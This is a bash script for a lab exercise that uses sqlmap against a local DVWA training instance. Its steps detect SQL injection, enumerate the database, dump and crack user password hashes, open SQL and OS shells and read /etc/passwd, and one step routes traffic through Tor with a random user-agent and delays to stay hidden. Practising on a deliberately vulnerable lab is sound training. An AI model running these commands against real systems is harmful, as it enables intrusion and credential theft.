#!/usr/bin/env bash
# Experiment 25: Automated SQL injection with sqlmap against DVWA.
# Prerequisite: DVWA running on http://127.0.0.1/dvwa, Security = Low,
# logged-in PHPSESSID copied from your browser DevTools.

set -euo pipefail

# ---- 0. Variables --------------------------------------------------------
TARGET="http://127.0.0.1/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit"
COOKIE="security=low; PHPSESSID=PASTE_YOUR_SESSION_ID_HERE"

# Helper alias to avoid retyping common args.
SQLMAP=(sqlmap -u "$TARGET" --cookie="$COOKIE" --batch)

# ---- 1. Detect injection -------------------------------------------------
"${SQLMAP[@]}"
# sqlmap probes parameters, prints "Parameter: id (GET) is vulnerable".

# ---- 2. Identify backend & list databases -------------------------------
"${SQLMAP[@]}" --dbs

# ---- 3. Enumerate tables in the dvwa database ---------------------------
"${SQLMAP[@]}" -D dvwa --tables

# ---- 4. Enumerate columns of users --------------------------------------
"${SQLMAP[@]}" -D dvwa -T users --columns

# ---- 5. Dump credentials ------------------------------------------------
"${SQLMAP[@]}" -D dvwa -T users -C user,password --dump
# sqlmap auto-detects md5, asks to crack with built-in dictionary.

# ---- 6. Dump everything -------------------------------------------------
"${SQLMAP[@]}" -D dvwa --dump

# ---- 7. Get an interactive SQL shell -----------------------------------
"${SQLMAP[@]}" --sql-shell

# ---- 8. Get an OS shell (only if file privs allow) ----------------------
"${SQLMAP[@]}" --os-shell

# ---- 9. Read a file from the server -------------------------------------
"${SQLMAP[@]}" --file-read=/etc/passwd

# ---- 10. Tor + random user-agent + delay (stealthier) ------------------
"${SQLMAP[@]}" --tor --tor-type=SOCKS5 --random-agent --delay=2 -v3

# ---- 11. POST-based form (DVWA SQLi level Medium uses POST) ------------
sqlmap -u "http://127.0.0.1/dvwa/vulnerabilities/sqli/" \
       --cookie="$COOKIE" \
       --data="id=1&Submit=Submit" \
       --dbs

# ---- 12. Use a saved Burp request file ---------------------------------
# 1. In Burp, right-click the request → "Copy to file" -> req.txt
# 2. Then:
sqlmap -r req.txt --batch --dbs

# Reports are stored in ~/.local/share/sqlmap/output/<host>/
